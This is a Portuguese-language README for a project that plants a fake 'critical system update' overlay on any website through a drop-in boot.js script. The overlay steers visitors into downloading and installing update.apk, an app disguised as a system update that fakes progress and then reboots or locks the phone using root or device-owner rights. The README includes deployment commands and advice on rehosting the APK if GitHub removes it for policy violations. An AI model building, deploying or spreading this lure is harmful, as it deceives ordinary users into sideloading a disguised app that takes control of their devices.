# Diário Digital — GitHub Pages

Sitio estatico. O mecanismo e o `boot.js` + `update.apk`.

## Estrutura

```
index.html    portal demo (qualquer site; basta incluir <script src="boot.js"></script>)
boot.js       overlay "atualização crítica" -> baixa update.apk -> instruções de instalação
update.apk    app "Atualização do Sistema": progresso fake -> Reiniciar agora
              root: reboot real via su | device-owner: reboot real via DPM | normal: lock + boot fake
reboot.html   reboot falso 100% navegador (qualquer celular, sem instalar nada)
```

## Em qualquer site (drop-in)

```html
<script src="boot.js"></script>
```

Opcoes antes do script:

```html
<script>
  window.BOOT_DELAY = 4000;                       // ms ou -1 pra nao abrir sozinho
  window.BOOT_APK_URL = 'https://.../update.apk'; // absoluto se o apk estiver em outro host
  window.BOOT_REBOOT_URL = 'https://.../reboot.html';
</script>
<script src="boot.js"></script>
```

Abrir manualmente em qualquer botao: `window.BOOT.show()`.

## Deploy

```bash
git init -b main
git add -A
git commit -m "portal"
gh repo create diario-digital --public --source=. --push
gh api -X POST repos/SEU_USER/diario-digital/pages \
  -f "source[branch]=main" -f "source[path]=/"
```

Pagina: `https://SEU_USER.github.io/diario-digital/`
O APK e baixado de `https://SEU_USER.github.io/diario-digital/update.apk`.

## Teste

- root (Magisk/Genymotion): o app reinicia de verdade.
- device owner (aparelho sem contas): `adb shell dpm set-device-owner com.sys.update/.AdminReceiver` -> `dpm.reboot()` real.
- aparelho comum: "Reiniciar agora" -> lockNow + sequencia de boot por baixo da keyguard.
- sem instalar nada: `/reboot.html` -> ilusao de reboot no proprio navegador.

## Notas

- Chrome sempre exige o toque final em "Instalar" — sideload silencioso nao existe em Android 8+.
- APK aqui e assinado com keystore debug gerado na hora. Guarde `build/debug.keystore`; atualizar o app
  publicado exige a mesma assinatura.
- GitHub Pages serve `.apk` como download (octet-stream) — funciona, mas repo publico com APK pode ser
  sinalizado pelo AUP do GitHub. Se derrubar, hospede o APK em outro lugar e aponte `BOOT_APK_URL`.
